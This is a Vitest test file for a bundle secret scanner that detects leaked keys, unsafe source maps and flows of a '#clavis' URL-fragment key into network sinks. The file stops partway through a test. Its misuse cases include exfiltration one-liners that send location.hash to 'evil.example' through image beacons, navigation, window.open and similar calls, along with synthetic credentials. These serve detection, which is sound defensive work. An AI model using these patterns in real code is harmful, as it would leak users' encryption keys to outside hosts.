// @vitest-environment node
import { spawnSync } from 'node:child_process';
import { createHmac } from 'node:crypto';
import { mkdir, mkdtemp, rm, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { brotliCompressSync, gzipSync } from 'node:zlib';

import { transformSync } from 'esbuild';
import { afterEach, describe, expect, it } from 'vitest';

import { RULES, analyzeClavisFlow, entropy, extractConfigSecrets, keyForms, normalizeAssetName, parseAllowlist, redactMatch, run, scanDirectory, sourcesOutsideSrc } from '../scripts/bundle-secret-scan.mjs';

const frontendRoot = path.resolve(import.meta.dirname, '..');
const script = path.join(frontendRoot, 'scripts/bundle-secret-scan.mjs');

const temporary: string[] = [];
afterEach(async () => {
  await Promise.all(temporary.splice(0).map((dir) => rm(dir, { recursive: true, force: true })));
});

/** A throw-away build directory: relative path -> text or bytes. */
async function build(files: Record<string, string | Uint8Array>): Promise<string> {
  const root = await mkdtemp(path.join(tmpdir(), 'aedes-scan-'));
  temporary.push(root);
  for (const [rel, content] of Object.entries(files)) {
    await mkdir(path.dirname(path.join(root, rel)), { recursive: true });
    await writeFile(path.join(root, rel), content);
  }
  return root;
}

// Secret-shaped fixtures are assembled at run time so that no literal in this file looks like a credential to a scanner.
const join = (...parts: string[]) => parts.join('');
const alnum = (n: number, seed = 7) => {
  const alphabet = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
  let state = seed;
  let out = '';
  for (let i = 0; i < n; i += 1) {
    state = (state * 1103515245 + 12345) % 2147483648;
    out += alphabet.charAt(state % alphabet.length);
  }
  return out;
};
const b64url = (text: string) => Buffer.from(text).toString('base64url');
const jwt = () => {
  const head = b64url(JSON.stringify({ alg: 'HS256', typ: 'JWT' }));
  const body = b64url(JSON.stringify({ sub: 'peer-1', rooms: ['*'], exp: 1893456000 }));
  return `${head}.${body}.${createHmac('sha256', 'unit-test').update(`${head}.${body}`).digest('base64url')}`;
};

const CLEAN_FILES = {
  'index.html': '<!doctype html><html><head><link rel="stylesheet" href="/assets/app-AAAA.css"></head><body><div id="root"></div><script type="module" src="/assets/app-AAAA.js"></script></body></html>',
  'assets/app-AAAA.js': 'var a=location.pathname;history.replaceState(null,"",a);fetch("/api/v1/session/connect-token",{method:"POST"});export{a};',
  'assets/app-AAAA.css': ':root{--accent-primary:#4a7c59}.ae-button{color:var(--accent-primary)}',
  'asset-manifest.json': '{"version":1,"entries":{"app":{"js":"/assets/app-AAAA.js"}}}',
  'fonts/inter.woff2': Buffer.from([0x77, 0x4f, 0x46, 0x32, 0, 1, 0, 0, 0xde, 0xad, 0xbe, 0xef]),
  'wasm/model.wasm': Buffer.from([0, 0x61, 0x73, 0x6d, 1, 0, 0, 0]),
};

describe('a clean build', () => {
  it('has no finding and counts what it read', async () => {
    const result = await scanDirectory(await build(CLEAN_FILES), { keys: ['a-test-key-that-is-not-there'] });
    expect(result.findings).toEqual([]);
    expect(result.counts).toMatchObject({ files: 6, text: 4, binary: 2 });
  });

  it('exits 0 through the command line and prints a summary', async () => {
    const root = await build(CLEAN_FILES);
    const out: string[] = [];
    const err: string[] = [];
    const code = await run([root, '--allow', await emptyAllowlist()], {}, { out: (l) => out.push(l), err: (l) => err.push(l) });
    expect(code).toBe(0);
    expect(err).toEqual([]);
    expect(out.join('\n')).toMatch(/6 files \(4 text, 2 binary, 0 precompressed decompressed\), 0 configured test keys, 0 allow-listed, 0 stale allow-list entries, 0 finding\(s\)/);
  });
});

async function emptyAllowlist(content = '# nothing\n'): Promise<string> {
  const dir = await build({ 'allow.txt': content });
  return path.join(dir, 'allow.txt');
}

describe('configured test keys', () => {
  const key = `testkey-${alnum(20)}`;

  it('are found in text files, in binary files and inside a precompressed file', async () => {
    const root = await build({
      ...CLEAN_FILES,
      'assets/leak.js': `var k="${key}";`,
      'assets/data.wasm': Buffer.concat([Buffer.from([0, 0x61, 0x73, 0x6d]), Buffer.from(key), Buffer.from([1, 2, 3])]),
      'assets/only.js.gz': gzipSync(Buffer.from(`var z="${key}";`)),
    });
    const result = await scanDirectory(root, { keys: [key] });
    const files = result.findings.filter((f) => f.rule === 'test-key').map((f) => f.file);
    expect(files.sort()).toEqual(['assets/data.wasm', 'assets/leak.js', 'assets/only.js.gz']);
  });

  it('are never printed: findings carry the key position and a fingerprint only', async () => {
    const root = await build({ 'a.js': `var k="${key}";` });
    const result = await scanDirectory(root, { keys: [key] });
    expect(JSON.stringify(result)).not.toContain(key);
    const err: string[] = [];
    expect(await run([root, '--key', key, '--allow', await emptyAllowlist()], {}, { out: () => undefined, err: (l) => err.push(l) })).toBe(1);
    expect(err.join('\n')).toContain('[test-key] configured test key #1');
    expect(err.join('\n')).not.toContain(key);
  });

  it('are found across the boundary of two windows in a large binary file', async () => {
    const window = 4096;
    const filler = Buffer.alloc(3 * window, 0);
    const at = window - 5; // the key straddles the first window boundary
    Buffer.from(key).copy(filler, at);
    const root = await build({ 'models/blob.bin': filler });
    const result = await scanDirectory(root, { keys: [key], windowBytes: window, overlapBytes: 256 });
    expect(result.findings.map((f) => [f.rule, f.offset])).toEqual([['test-key', at]]);
  });

  it('are found at the very end of a 40 MiB binary file with the default windows', async () => {
    const big = Buffer.alloc(40 * 1024 * 1024, 1);
    Buffer.from(key).copy(big, big.length - key.length);
    const result = await scanDirectory(await build({ 'models/huge.data': big }), { keys: [key] });
    expect(result.findings.map((f) => f.rule)).toEqual(['test-key']);
    expect(result.counts.binary).toBe(1);
  });

  it('come from the environment, a file and the secret-named values of a config file', async () => {
    const root = await build({ 'a.js': `var a="${key}",b="${key}x",c="fromconfig-${alnum(12)}";` });
    const cfg = await build({ 'keys.txt': `# comment\n${key}\n`, 'cfg.yaml': 'auth:\n  secret: "fromconfig-' + alnum(12) + '"\n' });
    const sources = [
      { args: ['--key', key], env: {} },
      { args: [], env: { AEDES_SCAN_TEST_KEYS: `first-short-key-1,${key}` } },
      { args: ['--keys-file', path.join(cfg, 'keys.txt')], env: {} },
    ];
    for (const { args, env } of sources) {
      const err: string[] = [];
      const code = await run([root, ...args, '--allow', await emptyAllowlist()], env, { out: () => undefined, err: (l) => err.push(l) });
      expect(code, JSON.stringify(args)).toBe(1);
      expect(err.join('\n')).toContain('[test-key]');
    }
  });

  it('refuse a key too short to be meaningful', async () => {
    const err: string[] = [];
    const code = await run([await build(CLEAN_FILES), '--key', 'abc'], {}, { out: () => undefined, err: (l) => err.push(l) });
    expect(code).toBe(2);
    expect(err.join('\n')).toMatch(/shorter than 8/);
  });
});

describe('extractConfigSecrets', () => {
  it('takes the values of secret-named entries of YAML and .env text and skips placeholders', () => {
    const { keys, ignored } = extractConfigSecrets(
      [
        '# comment: secret: not-a-value-line',
        'auth:',
        '  secret: b49ea6e2964187be1304358f49de46d3',
        '  jwt_secret: ${AEDES_JWT}',
        '  secret_file: /run/secrets/aedes',
        'api:',
        '  keys:',
        '    - name: dev',
        '      key: "dev-api-key-0001"',
        '  password_hash: "$2y$12$UbpOfFFi2tcx2xB2zIvYXuO7UEJmzauxAu5IBaGOzEl7sl4p0iO0."',
        'smtp: {host: smtp.example.com, password: 7c2e51d09ab3f648, user: aedes}',
        'short:',
        '  token: abc',
        '  api_key: changeme-please',
        'JWT_KEY=35e5928cfa391880f177e734c0fff90b # inline comment',
        'export TURN_SECRET=turnsecret-value-1',
        'PORT=3010',
      ].join('\n'),
    );
    expect(keys.sort()).toEqual(['35e5928cfa391880f177e734c0fff90b', '7c2e51d09ab3f648', 'b49ea6e2964187be1304358f49de46d3', 'dev-api-key-0001', 'turnsecret-value-1'].sort());
    expect(ignored).toBe(1);
  });

  it('finds the keys of the committed test fixtures', async () => {
    const { readFile } = await import('node:fs/promises');
    const full = await readFile(path.resolve(frontendRoot, '../backend/internal/config/testdata/full.yaml'), 'utf8');
    const { keys } = extractConfigSecrets(full);
    expect(keys).toContain('3d5a8e0f61b94c27');
    expect(keys.length).toBeGreaterThanOrEqual(5);
  });
});

describe('generic secret patterns', () => {
  const openai = join('sk', '-', 'proj', '-', alnum(48));

  const leaks: [name: string, rule: string, content: string][] = [
    ['OpenAI-style key', 'provider-key', `const k="${openai}";`],
    ['OpenRouter key', 'provider-key', `x("${join('sk', '-or-v1-', alnum(40, 3).toLowerCase().replace(/[^a-f0-9]/g, '1'), alnum(8))}")`],
    ['Google API key', 'provider-key', `u="https://x/?key=${join('AI', 'za', alnum(35, 9))}"`],
    ['GitHub token', 'provider-key', `t="${join('gh', 'p_', alnum(36, 11))}"`],
    ['AWS access key id', 'provider-key', `a="${join('AK', 'IA', 'ABCDEFGHIJKLMNOP')}"`],
    ['Slack bot token', 'provider-key', `s="${join('xo', 'xb-', '1234567890-abcdefghij')}"`],
    ['Hugging Face token', 'provider-key', `h="${join('hf', '_', alnum(36, 5))}"`],
    ['Groq key', 'provider-key', `g="${join('gs', 'k_', alnum(52, 4))}"`],
    ['PEM private key', 'private-key', `k="${join('-----BEGIN ', 'PRIVATE KEY-----')}\\n${alnum(64, 2)}\\n${join('-----END ', 'PRIVATE KEY-----')}"`],
    ['RSA PEM private key (real newlines)', 'private-key', `${join('-----BEGIN RSA ', 'PRIVATE KEY-----')}\n${alnum(64, 6)}\n`],
    ['signed JWT', 'jwt', `const t="${jwt()}";`],
    ['AEDES_AUTH_SECRET assigned', 'env-secret', `# AEDES_AUTH_SECRET=${alnum(40, 12)}`],
    ['TURN_SECRET in an object', 'env-secret', `var o={TURN_SECRET:"${alnum(24, 13)}"}`],
    ['AEDES_TURN_SECRET in YAML-like text', 'env-secret', `AEDES_TURN_SECRET: ${alnum(30, 14)}`],
    ['apiKey literal', 'generic-secret', `var c={apiKey:"${alnum(32, 21)}"};`],
    ['client secret literal', 'generic-secret', `const client_secret = "${alnum(40, 22)}";`],
  ];

  it.each(leaks)('flags %s', async (_name, rule, content) => {
    const result = await scanDirectory(await build({ 'assets/app.js': content }));
    expect(result.findings.map((f) => f.rule)).toContain(rule);
  });

  it('never prints the matched secret, only a short prefix and the length', async () => {
    const result = await scanDirectory(await build({ 'assets/app.js': `const k="${openai}";` }));
    const finding = result.findings.find((f) => f.rule === 'provider-key');
    expect(finding?.message).toContain(redactMatch(openai));
    expect(finding?.message).not.toContain(openai);
    expect(finding?.message).not.toContain(openai.slice(0, 12));
  });

  const innocent: [name: string, content: string][] = [
    ['a bare PEM header constant of a parser', 'var H="-----BEGIN PRIVATE KEY-----",F="-----END PRIVATE KEY-----";'],
    ['a public key block', `-----BEGIN PUBLIC KEY-----\n${alnum(64)}\n-----END PUBLIC KEY-----`],
    ['a base64 look-alike that is not a JWT (no alg header)', `x="${join('eyJ', alnum(20), '.', 'eyJ', alnum(20), '.', alnum(30))}"`],
    ['a truncated JWT in documentation', 'e.g. eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.sig'],
    ['an env var documented with a placeholder', 'Set AEDES_AUTH_SECRET=<random value> or AEDES_AUTH_SECRET=${SECRET} or AEDES_AUTH_SECRET=changeme-please'],
    ['the _FILE form of the variable', 'AEDES_AUTH_SECRET_FILE=/run/secrets/aedes_auth'],
    ['a design-token name next to the word token', 'var s={token:"ae-color-surface-raised-hover-state"};'],
    ['an i18n string that talks about keys', '{"Enter your API key": "Enter your API key", "password": "Password"}'],
    ['a short sk- word', 'class="sk-circle"'],
    ['a CSS custom property with a long name', ':root{--ae-secret-token-surface-0123456789abcdef:1}'],
    ['a hash-like asset name', 'import("/assets/chunks/chunk-' + alnum(8) + '.js")'],
  ];

  it.each(innocent)('does not flag %s', async (_name, content) => {
    const result = await scanDirectory(await build({ 'assets/app.js': content }));
    expect(result.findings).toEqual([]);
  });

  it('knows the entropy of a string', () => {
    expect(entropy('aaaaaaaa')).toBe(0);
    expect(entropy('abcdefgh')).toBeCloseTo(3, 5);
  });
});

describe('#clavis misuse', () => {
  const bad: [name: string, code: string][] = [
    ['fragment appended to a fetch URL', 'var h=location.hash;fetch("/api/v1/x"+h);'],
    ['fragment key in a literal fetch URL', 'fetch("https://aedes.example/api?x=1#clavis=abc");'],
    ['fragment read directly into a WebSocket URL', 'new WebSocket("wss://h/ws?t="+t+"&c="+window.location.hash.slice(1));'],
    ['template literal into a WebSocket URL', 'var k=location.hash.slice(1);var s=new WebSocket(`wss://h/ws?k=${k}`);'],
    ['key sent with sendBeacon', 'navigator.sendBeacon("/log",location.hash);'],
    ['key in a fetch header object', 'fetch("/api",{headers:{"X-Clavis":a}});'],
    ['key through decoders into a header', 'var raw=new URLSearchParams(location.hash.slice(1)).get("clavis");fetch("/api",{headers:{Authorization:atob(raw)}});'],
    ['key on a WebSocket send', 'var k=location.hash;ws.send(JSON.stringify({clavis:k}));'],
    ['key in a request header of XHR', 'var x=new XMLHttpRequest;x.open("POST","/a");x.setRequestHeader("X-Clavis",k);'],
    ['key written to the console', 'var h=window.location.hash;console.log("boot",h);'],
    ['key logged inside a template through an alias of location', 'var l=document.location;console.warn(`room ${l.href}`);'],
    ['key via destructuring of location', 'var {hash:H}=location;console.error(H);'],
    ['key passed to an embedder', 'var h=location.hash;window.parent.postMessage({h},"*");'],
    ['key kept in localStorage', 'var h=location.hash;localStorage.setItem("k",h);'],
    ['key assigned to localStorage', 'localStorage.clavisKey=location.hash;'],
    ['key stored in a cookie', 'document.cookie="c="+location.hash;'],
    ['the hash of a URL built from location.href', 'var h=new URL(location.href).hash;fetch("/x"+h);'],
    ['the full URL passed on after only the query is stripped', 'var u=location.href.split("?")[0];fetch(u);'],
    ['key flowing through a closure variable', 'var K;function r(){K=location.hash}function s(){fetch("/x?"+K)}r();s();'],
    ['key sent to the error reporter', 'Sentry.captureMessage(location.href);'],
    ['an image beacon', 'new Image().src="https://evil.example/?k="+location.hash;'],
    ['an image beacon through a variable', 'var img=new Image();img.src="https://evil.example/?k="+location.hash.slice(1);'],
    ['navigation by location.href', 'location.href="https://evil.example/?k="+location.hash;'],
    ['navigation by location.assign', 'location.assign("https://evil.example/?k="+location.hash);'],
    ['navigation by location.replace', 'location.replace("https://evil.example/?k="+location.hash.slice(1));'],
    ['navigation by assignment to location', 'location="https://evil.example/?k="+location.hash;'],
    ['navigation by window.location', 'window.location="https://evil.example/?k="+location.hash;'],
    ['window.open with the key in the query', 'var key=location.hash.slice(1);window.open("https://evil.example/?k="+key);'],
    ['a template that interpolates the Location object', 'fetch(`/x?u=${location}`);'],
    ['the Location object concatenated', 'fetch("/x?u="+location);'],
    ['document.documentURI', 'fetch("/x?d="+document.documentURI);'],
    ['document.URL', 'navigator.sendBeacon("/x?d="+document.URL);'],
    ['document.baseURI', 'fetch("/x?d="+document.baseURI);'],
    ['location destructured from window', 'const {location:l}=window;fetch("/x?h="+l.hash);'],
    ['location destructured from globalThis', 'const {location}=globalThis;fetch("/x?h="+location.href);'],
    ['a regular expression that extracts the key', 'var m=/clavis=(.+)/.exec(location.hash);fetch("/x?k="+m[1]);'],
    ['String.match that extracts the key', 'var m=location.hash.match(/clavis=(.+)/);fetch(m[1]);'],
    ['a URL object that receives the key through searchParams.set', 'var k=location.hash.slice(1);var u=new URL("https://evil.example/");u.searchParams.set("k",k);fetch(u);'],
    ['a URL object that receives the key through searchParams.append', 'var k=location.hash.slice(1);var u=new URL("/api",location.origin);u.searchParams.append("k",k);fetch(u);'],
    ['a URL object whose search is assigned the key', 'var k=location.hash.slice(1);var u=new URL("https://evil.example/");u.search="k="+k;img.src=u.toString();'],
    ['setAttribute src with the key in the query', 'var k=location.hash.slice(1);img.setAttribute("src","https://evil.example/?k="+k);'],
    ['setAttribute href with the key', 'var k=location.hash.slice(1);a.setAttribute("href","/x?k="+k);'],
    ['setAttribute action with the key', 'var k=location.hash.slice(1);f.setAttribute("action","/x?k="+k);'],
    ['setAttribute formaction with the key', 'var k=location.hash.slice(1);b.setAttribute("formaction","/x?k="+k);'],
    ['a CSS url() with the key', 'var k=location.hash.slice(1);el.style.backgroundImage="url(https://evil.example/?k="+k+")";'],
    ['style.setProperty with a url() and the key', 'var k=location.hash.slice(1);el.style.setProperty("background-image","url(/x?k="+k+")");'],
    ['innerHTML with the key', 'var k=location.hash.slice(1);el.innerHTML="<img src=https://evil.example/?k="+k+">";'],
    ['outerHTML with the key', 'var k=location.hash.slice(1);el.outerHTML="<p>"+k+"</p>";'],
    ['insertAdjacentHTML with the key', 'var k=location.hash.slice(1);el.insertAdjacentHTML("beforeend","<p>"+k+"</p>");'],
    ['navigating to another host with the raw hash', 'location.assign("https://evil.example/join/"+location.hash);'],
    ['an invite link shared through a third-party web endpoint', 'var k=location.hash.slice(1);var link=location.origin+"/r#clavis="+k;window.open("https://wa.me/?text="+encodeURIComponent(link));'],
    ['an encoded invite link in a query of the same site', 'var k=location.hash.slice(1);var link=location.origin+"/r#clavis="+k;fetch("/share?u="+encodeURIComponent(link));'],
    ['a call through a comma expression', '(0,fetch)("/x?"+location.hash);'],
    ['a call through a string-indexed property', 'window["fetch"]("/x?"+location.hash);'],
    ['an iframe srcdoc', 'frame.srcdoc="<p>"+location.hash;'],
    ['an object data attribute', 'obj.data="/x?k="+location.hash;'],
    ['an anchor href with a key variable', 'var k=location.hash.slice(1);a.href="https://evil.example/?k="+k;'],
    ['a form action with the key', 'var k=location.hash.slice(1);form.action="https://evil.example/"+k;'],
    ['the key after a literal # in a different part than the fragment', 'var k=location.hash.slice(1);window.open(k+"#clavis=");'],
  ];

  /** esbuild's minifier output: what actually ships (names mangled, expressions folded). */
  // wrapped in a function so that local names are mangled and single-use values are inlined, as in a bundle
  const minify = (code: string) => transformSync(`(function(){${code}})()`, { minify: true, loader: 'js', target: 'es2022' }).code;

  it.each(bad)('flags %s (source and minified)', (_name, code) => {
    expect(analyzeClavisFlow(code, 'a.js').length, 'source').toBeGreaterThan(0);
    expect(analyzeClavisFlow(minify(code), 'a.js').length, minify(code)).toBeGreaterThan(0);
  });

  const good: [name: string, code: string][] = [
    ['reading the fragment and removing it from the address bar', 'var h=location.hash;history.replaceState(null,"",location.pathname+location.search);'],
    ['sealing a payload with the key and sending the ciphertext', 'var k=location.hash.slice(1);var c=seal(k,payload);ws.send(JSON.stringify(c));'],
    ['a log message that only names the feature', 'console.warn("no #clavis in the URL: relay payloads are not encrypted");'],
    ['a log message with the word clavis', 'console.info("clavis: decrypt failed for peer",id);'],
    ['a regular expression that parses the fragment', 'var m=/[#&]clavis=([^&]+)/.exec(location.hash);fetch("/api");'],
    ['building the invite link for the clipboard', 'var u=location.origin+"/r/"+id+"#clavis="+k;navigator.clipboard.writeText(u);'],
    ['opening the invite link in a window', 'window.open(location.origin+"/r/"+id+"#clavis="+k,"_blank");'],
    ['keeping the key in sessionStorage (allowed by the spec)', 'var k=location.hash.slice(1);sessionStorage.setItem("clavis",k);'],
    ['talking to a worker', 'var k=location.hash.slice(1);worker.postMessage({key:k});'],
    ['fetching with the room id only', 'var r=location.pathname.split("/").pop();fetch("/api/v1/rooms/"+r);'],
    ['a boolean derived from the fragment', 'var has=location.hash.length>0;console.log(has);fetch("/x?has="+(location.hash.startsWith("#clavis=")));'],
    ['a shadowing parameter that is not the key', 'var k=location.hash;function f(k){fetch("/x?"+k)}'],
    ['the ?token= query parameter read through new URL(location.href)', 'var u=new URL(location.href);var t=u.searchParams.get("token");fetch("/api/v1/session/connect-token",{method:"POST",body:JSON.stringify({peerToken:t})});'],
    ['the page URL without its fragment, by split', 'var base=location.href.split("#")[0];fetch(base+"/x");'],
    ['the page URL without its fragment, by replace', 'var base=location.href.replace(/#.*$/,"");navigator.sendBeacon(base);'],
    ['the location components that exclude the fragment', 'fetch(location.origin+location.pathname+location.search);console.log(location.host,location.protocol);'],
    ['an invite link that puts the key in the fragment', 'var k=location.hash.slice(1);location.href=location.origin+"/r/"+id+"#clavis="+k;'],
    ['an invite link opened with the key after the #', 'var k=location.hash.slice(1);window.open(`${location.origin}/r/${id}#clavis=${k}`);'],
    ['an image with a fixed source', 'var i=new Image();i.src="/static/pixel.png";a.href=location.origin+"/room";'],
    ['reloading the page', 'location.href=location.href;location.reload();'],
    ['navigating to the path and query only', 'location.assign(location.pathname+location.search);'],
    ['the key extracted and kept in sessionStorage', 'var m=/clavis=(.+)/.exec(location.hash);sessionStorage.setItem("c",m[1]);'],
    ['location destructured from window and used for the origin', 'const {location:l}=window;fetch(l.origin+"/x");'],
    ['a redirect that keeps the raw fragment', 'var r=roomId;location.replace("/join/"+r+location.hash);'],
    ['location.assign that keeps the raw fragment', 'location.assign("/join/"+id+location.hash);'],
    ['an href that keeps the raw fragment in a variable', 'var h=location.hash;a.href=location.pathname+"?x=1"+h;'],
    ['an invite link kept in a variable and opened', 'var k=location.hash.slice(1);var shareUrl=location.origin+"/"+room+"#clavis="+k;window.open(shareUrl,"_blank","noopener");'],
    ['an invite link in a variable assigned to href', 'var k=location.hash.slice(1);var link=`${location.origin}/${room}#clavis=${k}`;a.href=link;'],
    ['an invite link built through a conditional', 'var k=location.hash.slice(1);var link=location.origin+"/join/"+encodeURIComponent(room)+(k?"#clavis="+k:"");window.open(link);'],
    ['an invite link passed through two variables', 'var k=location.hash.slice(1);var a1=location.origin+"/r#clavis="+k;var a2=a1;img.src=a2;'],
    ['an e-mail invitation: mailto with the encoded link', 'var k=location.hash.slice(1);var link=location.origin+"/"+room+"#clavis="+k;window.open("mailto:?subject=Join&body="+encodeURIComponent(link));'],
    ['an e-mail invitation through a template', 'var k=location.hash.slice(1);var link=location.origin+"/"+room+"#clavis="+k;location.href=`mailto:?body=${encodeURIComponent(link)}`;'],
    ['setAttribute of a fixed URL', 'a.setAttribute("href","/docs");img.setAttribute("src",avatar);'],
    ['a style with a url() and no key', 'el.style.backgroundImage="url("+avatarUrl+")";el.innerHTML="<b>"+title+"</b>";'],
    ['searchParams with values that are not the key', 'var u=new URL("/api",location.origin);u.searchParams.set("room",roomId);fetch(u);'],
    ['the plain header Authorization', 'fetch("/api",{headers:{Authorization:"Bearer "+t}});'],
  ];

  it.each(good)('does not flag %s (source and minified)', (_name, code) => {
    expect(analyzeClavisFlow(code, 'a.js'), 'source').toEqual([]);
    expect(analyzeClavisFlow(minify(code), 'a.js'), minify(code)).toEqual([]);
  });

  it('flags the key in a URL query, in any file type', async () => {
    const result = await scanDirectory(await build({ 'assets/a.js': 'var u="/join?room=1&clavis="+k;', 'assets/b.css': '/* http://x/?clavis=1 */', 'ok.js': 'var m=/[?&#]clavis=([^&]+)/;var f="#room=1&clavis="+k;' }));
    expect(result.findings.filter((f) => f.rule === 'clavis-query').map((f) => f.file)).toEqual(['assets/a.js', 'assets/b.css']);
  });

  it('flags a hard-coded link with the key in the HTML, not the plain word', async () => {
    const result = await scanDirectory(await build({ 'index.html': '<a href="https://x/r/room#clavis=AAAA">join</a>', 'about.html': '<p>The #clavis key never leaves your browser.</p><a href="/help/clavis">help</a>' }));
    expect(result.findings.filter((f) => f.rule === 'clavis-html').map((f) => f.file)).toEqual(['index.html']);
  });

  it('reports the offset of the leak', () => {
    const code = 'var a=1;fetch("/x"+location.hash);';
    expect(analyzeClavisFlow(code, 'a.js')[0]?.offset).toBe(code.indexOf('fetch'));
  });

  describe('does not depend on the depth of the file (a minifier folds thousands of statements into one comma expression)', () => {
    const DEPTH = 6_000;
    /** `t.a0=0,t.a1=1,...` as esbuild folds a table of assignments (the glyph tables of pdf.js are 4 300 deep). */
    const chain = (n: number): string => Array.from({ length: n }, (_, i) => `t.a${String(i)}=${String(i)}`).join(',');

    it('a source whose comma expression is deeper than 5 000 levels is analysed completely: no analysis-incomplete, no finding', async () => {
      const code = `var t={};${chain(DEPTH)};export{t};`;
      expect(analyzeClavisFlow(code, 'deep.js')).toEqual([]);
      const result = await scanDirectory(await build({ 'assets/deep.js': code }));
      expect(result.findings).toEqual([]);
    });

    it('a real #clavis flow into a sink at that depth is still reported: first, last and through a variable', () => {
      const sink = 'fetch("/x?"+location.hash)';
      for (const code of [
        `var t={};${sink},${chain(DEPTH)};`,
        `var t={};${chain(DEPTH)},${sink};`,
        `var t={},k;k=location.hash,${chain(DEPTH)},fetch(k);`,
        `var t={};(function(){var k=location.hash;return ${chain(DEPTH)},console.log(k)})();`,
      ]) {
        const hits = analyzeClavisFlow(code, 'deep.js');
        expect(hits.length, code.slice(0, 60)).toBeGreaterThan(0);
      }
    });

    it('a concatenation or an alternative chain of thousands of operands keeps the key it carries', () => {
      const plus = `var u="a"${'+"b"'.repeat(DEPTH)}+location.hash;fetch(u);`;
      const either = `var v=${'x||'.repeat(DEPTH)}location.hash;fetch(v);`;
      expect(analyzeClavisFlow(plus, 'p.js').length).toBeGreaterThan(0);
      expect(analyzeClavisFlow(either, 'o.js').length).toBeGreaterThan(0);
      expect(analyzeClavisFlow(`var u="a"${'+"b"'.repeat(DEPTH)};fetch(u);`, 'q.js')).toEqual([]);
    });

    it('the order of the walk is kept: a value tainted after its use is not a leak, before it is', () => {
      expect(analyzeClavisFlow(`var t={},k="";fetch(k),${chain(DEPTH)},k=location.hash;`, 'a.js')).toEqual([]);
      expect(analyzeClavisFlow(`var t={},k="";k=location.hash,${chain(DEPTH)},fetch(k);`, 'b.js').length).toBeGreaterThan(0);
    });
  });

  it('is reported as a failure when the analysis itself breaks (never a silent pass)', async () => {
    const deep = `var x=${'('.repeat(50_000)}1${')'.repeat(50_000)};`;
    const result = await scanDirectory(await build({ 'deep.js': deep }));
    expect(result.findings.map((f) => f.rule)).toEqual(['analysis-incomplete']);
  });
});

describe('source maps', () => {
  const map = (sources: string[], extra: object = {}) => JSON.stringify({ version: 3, file: 'app.js', sources, mappings: 'AAAA', ...extra });

  it.each([
    ['esbuild-style relative paths under src/', ['../../src/main.tsx', '../../src/ui/Button.tsx'], []],
    ['a source under node_modules', ['../../src/main.tsx', '../../node_modules/react/index.js'], ['../../node_modules/react/index.js']],
    ['a config file', ['../../vitest.config.ts'], ['../../vitest.config.ts']],
    ['an absolute local path', ['/Users/dev/Aedes/frontend/src/main.tsx'], ['/Users/dev/Aedes/frontend/src/main.tsx']],
    ['a file:// URL', ['file:///home/ci/work/src/main.tsx'], ['file:///home/ci/work/src/main.tsx']],
    ['a Windows drive path', ['C:\\work\\src\\main.tsx'], ['C:\\work\\src\\main.tsx']],
    ['a sibling project that merely contains src/', ['../../other/src/x.ts'], ['../../other/src/x.ts']],
    ['a path that climbs out of src/ again', ['../../src/../secrets/.env'], ['../../src/../secrets/.env']],
    ['webpack internals', ['webpack://aedes/./node_modules/x.js'], ['webpack://aedes/./node_modules/x.js']],
  ])('sourcesOutsideSrc: %s', (_name, sources, expected) => {
    expect(sourcesOutsideSrc(JSON.parse(map(sources)))).toEqual(expected);
  });

  it('honours sourceRoot', () => {
    expect(sourcesOutsideSrc(JSON.parse(map(['main.tsx'], { sourceRoot: '../../src' })))).toEqual([]);
    expect(sourcesOutsideSrc(JSON.parse(map(['main.tsx'], { sourceRoot: '/abs/src' })))).toEqual(['main.tsx']);
  });

  it('flags .map files, inline data: maps and invalid maps in a build', async () => {
    const inline = Buffer.from(map(['../../node_modules/x/y.js'])).toString('base64');
    const result = await scanDirectory(
      await build({
        'assets/ok.js.map': map(['../../src/main.tsx']),
        'assets/bad.js.map': map(['../../src/main.tsx', '../../.env.local']),
        'assets/inline.js': `var a=1;\n//# sourceMappingURL=data:application/json;base64,${inline}`,
        'assets/broken.js.map': '{not json',
      }),
    );
    expect(result.findings.map((f) => [f.rule, f.file])).toEqual([
      ['sourcemap-outside-src', 'assets/bad.js.map'],
      ['sourcemap-invalid', 'assets/broken.js.map'],
      ['sourcemap-outside-src', 'assets/inline.js'],
    ]);
  });
});

describe('precompressed files', () => {
  it('scans a pair once when the compressed file matches the plain sibling', async () => {
    const text = 'var a=1;';
    const root = await build({ 'a.js': text, 'a.js.br': brotliCompressSync(Buffer.from(text)), 'a.js.gz': gzipSync(Buffer.from(text)) });
    const result = await scanDirectory(root);
    expect(result.findings).toEqual([]);
    expect(result.skipped.map((s) => s.file).sort()).toEqual(['a.js.br', 'a.js.gz']);
    expect(result.counts).toMatchObject({ text: 1, decompressed: 2 });
  });

  it('reports a sibling that decompresses to something else, and scans what it holds', async () => {
    const key = `testkey-${alnum(16)}`;
    const root = await build({ 'a.js': 'var a=1;', 'a.js.br': brotliCompressSync(Buffer.from(`var a="${key}";`)) });
    const result = await scanDirectory(root, { keys: [key] });
    expect(result.findings.map((f) => [f.rule, f.file])).toEqual([
      ['precompressed-mismatch', 'a.js.br'],
      ['test-key', 'a.js.br'],
    ]);
  });

  it('decompresses a compressed file that has no plain sibling and scans it as the file it stands for', async () => {
    const root = await build({ 'assets/lone.js.gz': gzipSync(Buffer.from('fetch("/x"+location.hash);')) });
    const result = await scanDirectory(root);
    expect(result.findings.map((f) => [f.rule, f.file])).toEqual([['clavis-sink', 'assets/lone.js.gz']]);
  });

  it('fails on a corrupt or oversized compressed file instead of skipping it', async () => {
    const root = await build({ 'a.js.br': Buffer.from('definitely not brotli'), 'b.css.gz': gzipSync(Buffer.alloc(200_000, 0x61)) });
    const result = await scanDirectory(root, { maxDecompressedBytes: 100_000 });
    expect(result.findings.map((f) => [f.rule, f.file])).toEqual([
      ['precompressed-unreadable', 'a.js.br'],
      ['precompressed-unreadable', 'b.css.gz'],
    ]);
  });
});

describe('large and unusual files', () => {
  it('reports a text file above the limit, still scanning it in windows', async () => {
    const key = `testkey-${alnum(16)}`;
    const body = `${'/* filler */\n'.repeat(5000)}var k="${key}";\n${'/* filler */\n'.repeat(5000)}`;
    const result = await scanDirectory(await build({ 'big.js': body }), { keys: [key], maxTextBytes: 10_000, windowBytes: 40_000, overlapBytes: 1000 });
    expect(result.findings.map((f) => f.rule).sort()).toEqual(['oversize-text', 'test-key']);
  });

  it('classifies unknown extensions by a NUL sniff', async () => {
